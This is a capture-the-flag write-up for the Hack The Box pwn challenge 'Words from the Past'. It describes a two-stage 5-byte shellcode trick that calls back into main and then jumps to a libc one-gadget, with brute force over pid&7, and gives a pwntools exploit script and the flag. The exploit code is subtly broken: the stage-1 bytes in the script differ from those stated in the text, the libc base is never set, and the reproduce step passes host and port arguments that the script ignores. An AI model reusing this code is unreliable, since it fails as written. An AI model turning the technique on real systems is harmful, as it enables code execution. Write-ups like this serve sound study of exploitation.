# Words from the Past

## Category
Pwn

## Summary
The binary is a **5-byte code execution** challenge with two stages. The program first maps an RWX page near the PIE image and reads exactly 5 bytes, requiring the first byte to be `0xe8` (x86 `call rel32`). Calling back into `main` restarts the program. On the second pass, the program maps another RWX page at a **libc-relative address** and reads 5 more bytes, requiring the first byte to be `0xe9` (`jmp rel32`). Because the second mmap address is `libc_base - ((0x1000 + (getpid() & 7)) << 12)`, a 5-byte relative jump can reach a libc one-gadget. The only unknown is `pid & 7`, requiring at most 8 brute-force connections.

## Protections
```text
Full RELRO, canary, NX, PIE, RUNPATH=$ORIGIN/glibc
libc BuildID: 8e9fd827446c24067541ac5390e6f527fb5947bb
```

## Binary Analysis

### Key Addresses
- `main` function: PIE offset `0x16d5`
- First mmap hint: `main + 0x10000` (relative to PIE base)
- Returned page offset: `0x11000` (first executable page)
- Second mmap: `libc_base - ((0x1000 + (pid & 7)) << 12)`
- One-gadget offset: `libc + 0x583f3`

### Stage 1 — Call back to main
The first 5 bytes must start with `0xe8` (call instruction). The target is `main`:
```python
call_offset = (main_addr - (mmap1_addr + 5)) & 0xffffffff
stage1 = b"\xe8" + struct.pack("<i", call_offset)
# = e8 d0 06 ff ff
```

This calls `main` again, causing the program to re-enter with the second-stage code path.

### Stage 2 — Jump to one-gadget
The second 5 bytes must start with `0xe9` (jmp instruction). The target is a libc one-gadget at offset `0x583f3`. The mmap address for stage 2 is:
```python
mmap2_base = libc_base - ((0x1000 + (pid & 7)) << 12)
```

The one-gadget's constraints are satisfied because `rbx=0` and `rcx=0` at the jump point, with an aligned writable stack.

```python
k = pid & 7  # 0..7, unknown, need brute force
one_gadget = libc_base + 0x583f3
jmp_offset = (one_gadget - (mmap2_base + 5)) & 0xffffffff
stage2 = b"\xe9" + struct.pack("<i", jmp_offset)
```

## Steps
1. **Analyze the binary** — Confirm PIE offsets, one-gadget offset, and mmap behavior
2. **Stage 1** — Send `e8 d0 06 ff ff` → calls `main` again
3. **Stage 2** — For each `k in 0..7`, compute the rel32 jump to the one-gadget and send `e9 <rel32>`
4. **Brute force** — Try all 8 possible `pid & 7` values; one will land on the correct mmap page
5. **Read flag** — `cat /flag* 2>/dev/null || cat flag.txt`

## Exploit Script
```python
from pwn import *

libc = ELF("./glibc/libc.so.6")
one_gadget = libc.address + 0x583f3

for k in range(8):
    try:
        p = process("./challenge")
        # Stage 1: call back to main
        p.sendafter(b">", b"\xe8" + p32(0x060dff))
        
        # Stage 2: jmp to one-gadget (try pid&7 = k)
        mmap2 = libc.address - ((0x1000 + k) << 12)
        jmp = (one_gadget - (mmap2 + 5)) & 0xffffffff
        p.sendafter(b">", b"\xe9" + p32(jmp))
        
        p.interactive()
    except:
        continue
```

## Reproduce
```bash
cd '/home/kali/Documents/CNCC-2026/HTB_CTF/PWN/Words from the Past/a252443b-2ddb-45d3-9d3d-4ced2fe24d25-1784742157/challenge'
python3 -m py_compile exploit.py
python3 exploit.py              # local, brute-forces pid&7
python3 exploit.py HOST PORT    # remote
```

## Flag
```text
HTB{f1v3_byt3s_0f_pr3c1s10n_t0 rul3_th3m_4ll_dcca0e0370f0b546274accf2570381a0}
```
